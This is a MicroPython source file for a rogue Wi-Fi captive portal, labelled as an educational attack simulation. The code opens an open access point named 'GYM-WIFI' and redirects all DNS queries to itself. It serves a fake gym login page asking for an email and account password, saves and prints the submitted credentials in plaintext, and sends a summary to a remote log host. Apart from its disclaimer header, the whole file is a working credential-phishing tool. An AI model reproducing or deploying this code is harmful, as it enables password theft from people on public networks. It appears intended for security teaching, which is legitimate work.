# ------------------------------------------------------------
#  NOT YOUR GYM - Fake Wi-Fi Attack Simulation
#  Copyright (c) 2025 Rumen Yordanov
#  For educational & research purposes only.
#  Do NOT use this project against real users or networks.
# ------------------------------------------------------------

import network
import socket
import time
import ure
import _thread
# ---------- CONFIG ----------
SSID = "GYM-WIFI"
AP_IP = "192.168.4.1"
REMOTE_LOG_URL = "http://192.168.4.17:8080/log"
LOG_FILE = "demo_creds.log"

# ---------- WIFI AP SETUP ----------
def start_ap():
    ap = network.WLAN(network.AP_IF)
    ap.active(True)

    # Set static IP for captive portal
    ap.ifconfig((AP_IP, "255.255.255.0", AP_IP, "8.8.8.8"))

    # OPEN NETWORK – NO PASSWORD
    ap.config(essid=SSID, security=0)

    time.sleep(2)
    print("AP active:", ap.active())
    print("SSID:", SSID)
    print("security mode:", ap.config("security"))
    print("AP config:", ap.ifconfig())
    return ap


# ---------- HTML PAGES ----------
def portal_page():
    return """HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<!DOCTYPE html>
<html>
<head>
  <title>NOT YOUR GYM – Guest Wi-Fi Access</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    body {
      margin: 0;
      padding: 0;
      font-family: -apple-system, BlinkMacSystemFont, system-ui, sans-serif;
      background: #111827;
      color: #e5e7eb;
      display: flex;
      justify-content: center;
      align-items: center;
      min-height: 100vh;
    }

    .card {
      background: #1f2937;
      padding: 28px 22px;
      border-radius: 14px;
      width: 88%;
      max-width: 420px;
      box-shadow: 0 20px 40px rgba(0,0,0,0.45);
    }

    .logo {
      width: 52px;
      height: 52px;
      margin: 0 auto 12px;
      border-radius: 50%;
      background: linear-gradient(135deg, #22c55e, #16a34a);
      display: flex;
      justify-content: center;
      align-items: center;
      font-size: 22px;
      font-weight: 700;
      color: #111827;
      box-shadow: 0 0 20px rgba(34,197,94,0.5);
    }

    h1 {
      text-align: center;
      margin: 0 0 6px;
      font-size: 20px;
    }

    .sub {
      text-align: center;
      color: #9ca3af;
      margin-bottom: 20px;
      font-size: 13px;
    }

    label {
      font-size: 13px;
      margin-bottom: 4px;
      display: block;
    }

    input {
      width: 100%;
      padding: 10px 12px;
      background: #111827;
      border: 1px solid #374151;
      border-radius: 10px;
      color: #e5e7eb;
      margin-bottom: 14px;
      font-size: 14px;
    }

    button {
      width: 100%;
      padding: 12px;
      background: linear-gradient(135deg, #22c55e, #16a34a);
      border: none;
      border-radius: 999px;
      color: #111827;
      font-size: 14px;
      font-weight: 600;
      letter-spacing: 0.05em;
    }
  </style>
</head>

<body>
  <div class="card">
    <div class="logo">GY</div>

    <h1>NOT YOUR GYM</h1>
    <div class="sub">Guest Wi-Fi Login</div>

    <form method="post" action="/submit">
      <label>Email</label>
      <input type="text" name="email" placeholder="you@example.com" required>

      <label>Password</label>
      <input type="password" name="password" placeholder="Account password" required>

      <button type="submit">Connect</button>
    </form>
  </div>
</body>
</html>
"""


def problem_page():
    return """HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<!DOCTYPE html>
<html>
<head>
  <title>Wi-Fi Service Unavailable</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    body {
      margin: 0;
      padding: 0;
      font-family: system-ui, sans-serif;
      background: #0f172a;
      color: #e2e8f0;
      height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      text-align: center;
      padding: 20px;
    }
    .box {
      max-width: 480px;
    }
    h1 {
      font-size: 22px;
      margin-bottom: 12px;
    }
    p {
      font-size: 14px;
      line-height: 1.4;
      opacity: 0.85;
    }
  </style>
</head>
<body>
  <div class="box">
    <h1>We apologize for the inconvenience</h1>
    <p>Our Wi-Fi service is temporarily unavailable.<br>
    Our team is working to restore connectivity as quickly as possible.</p>
  </div>
</body>
</html>
"""

def send_remote_log(email, password):
    # ⚠️ DO NOT SEND REAL PASSWORDS IN REAL USE.
    # Here we only send anonymised fields for lab/demo.

    
    timestamp = time.time()
    email_prefix = email.split("@")[0][:3] if "@" in email else email[:3]
    pw_length = len(password or "")
    pw_has_upper = any(c.isupper() for c in password or "")
    pw_has_digit = any(c.isdigit() for c in password or "")

    body = (
        "timestamp={}&email_prefix={}&pw_length={}&upper={}&digit={}"
        .format(
            timestamp,
            email_prefix,
            pw_length,
            int(pw_has_upper),
            int(pw_has_digit),
        )
    )

    try:
        
        proto_sep = "://"
        if proto_sep in REMOTE_LOG_URL:
            _, rest = REMOTE_LOG_URL.split(proto_sep, 1)
        else:
            rest = REMOTE_LOG_URL

        host_port, path = rest.split("/", 1)
        path = "/" + path

        if ":" in host_port:
            host, port_str = host_port.split(":", 1)
            port = int(port_str)
        else:
            host = host_port
            port = 80

        addr_info = socket.getaddrinfo(host, port)[0][-1]
        s = socket.socket()
        s.connect(addr_info)

        request = (
            "POST {} HTTP/1.1\r\n"
            "Host: {}\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: {}\r\n"
            "Connection: close\r\n"
            "\r\n"
            "{}"
        ).format(path, host, len(body), body)

        s.send(request.encode("utf-8"))
        
        try:
            s.recv(1024)
        except:
            pass
        s.close()
        print("Sent remote log event.")
    except Exception as e:
        print("Error sending remote log:", e)

# ---------- LOGGING ----------
def log_demo_credentials(email, password, raw_post):
    line = "{},{},{}\n".format(
        time.time(),
        email.replace(",", "_"),
        password.replace(",", "_")
    )
    try:
        with open(LOG_FILE, "a") as f:
            f.write(line)
    except Exception as e:
        print("Error writing log:", e)

    print("=== DEMO CREDENTIAL CAPTURE ===")
    print("Email:", email)
    print("Password:", password)
    print("Raw POST body:", raw_post)
    print("================================")

    # New: send anonymised event to remote log server
    send_remote_log(email, password)

# ---------- FORM PARSING ----------
def parse_form(body_str):
    params = {}
    for pair in body_str.split("&"):
        if "=" in pair:
            k, v = pair.split("=", 1)
            k = k.replace("+", " ")
            v = v.replace("+", " ")
            k = ure.sub("%([0-9A-Fa-f]{2})",
                        lambda m: chr(int(m.group(1), 16)), k)
            v = ure.sub("%([0-9A-Fa-f]{2})",
                        lambda m: chr(int(m.group(1), 16)), v)
            params[k] = v
    return params


# ---------- DNS CAPTIVE PORTAL ----------
def build_dns_response(data, ip_str):
    # Very small DNS answer: echo query, add one A record answer to ip_str
    transaction_id = data[0:2]
    flags = b'\x81\x80'           
    qdcount = data[4:6]           
    ancount = b'\x00\x01'         
    nscount = b'\x00\x00'
    arcount = b'\x00\x00'
    dns_header = transaction_id + flags + qdcount + ancount + nscount + arcount
    dns_question = data[12:]      

    answer = b'\xc0\x0c'          
    answer += b'\x00\x01'         
    answer += b'\x00\x01'         
    answer += b'\x00\x00\x00\x1e' 
    answer += b'\x00\x04'         
    answer += bytes(map(int, ip_str.split(".")))  # IPv4 in bytes

    return dns_header + dns_question + answer


def dns_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 53))
    print("DNS server listening on 53, sending all domains to", AP_IP)

    while True:
        try:
            data, addr = s.recvfrom(512)
            if not data:
                continue
            resp = build_dns_response(data, AP_IP)
            s.sendto(resp, addr)
        except Exception as e:
            print("DNS error:", e)


def start_dns_thread():
    _thread.start_new_thread(dns_server, ())


# ---------- HTTP SERVER ----------
def run_http_server():
    addr = socket.getaddrinfo("0.0.0.0", 80)[0][-1]
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(addr)
    s.listen(1)
    print("HTTP server listening on", addr)

    while True:
        cl, remote_addr = s.accept()
        try:
            cl.settimeout(5.0)

            # first read - headers (and maybe some body)
            request = cl.recv(1024)
            if not request:
                cl.close()
                continue

            header_end = request.find(b"\r\n\r\n")
            if header_end == -1:
                cl.sendall(portal_page())
                cl.close()
                continue

            header_bytes = request[:header_end]
            body = request[header_end + 4:]

            header_text = header_bytes.decode("utf-8", "ignore")
            first_line = header_text.split("\r\n")[0]
            parts = first_line.split(" ")
            method = parts[0]
            path = parts[1] if len(parts) > 1 else "/"

            # content-length?
            content_length = 0
            for line in header_text.split("\r\n"):
                if line.lower().startswith("content-length:"):
                    try:
                        content_length = int(line.split(":", 1)[1].strip())
                    except:
                        content_length = 0

            while len(body) < content_length:
                more = cl.recv(1024)
                if not more:
                    break
                body += more

            if method == "POST" and path == "/submit":
                body_str = body.decode("utf-8", "ignore")
                params = parse_form(body_str)
                email = params.get("email", "(none)")
                password = params.get("password", "(none)")
                log_demo_credentials(email, password, body_str)
                response = problem_page()
            else:
                # For captive portals, respond with our page on any GET path
                response = portal_page()

            cl.sendall(response)

        except Exception as e:
            print("HTTP client error:", e)

        finally:
            cl.close()


# ---------- MAIN ----------
ap = start_ap()
start_dns_thread()
run_http_server()
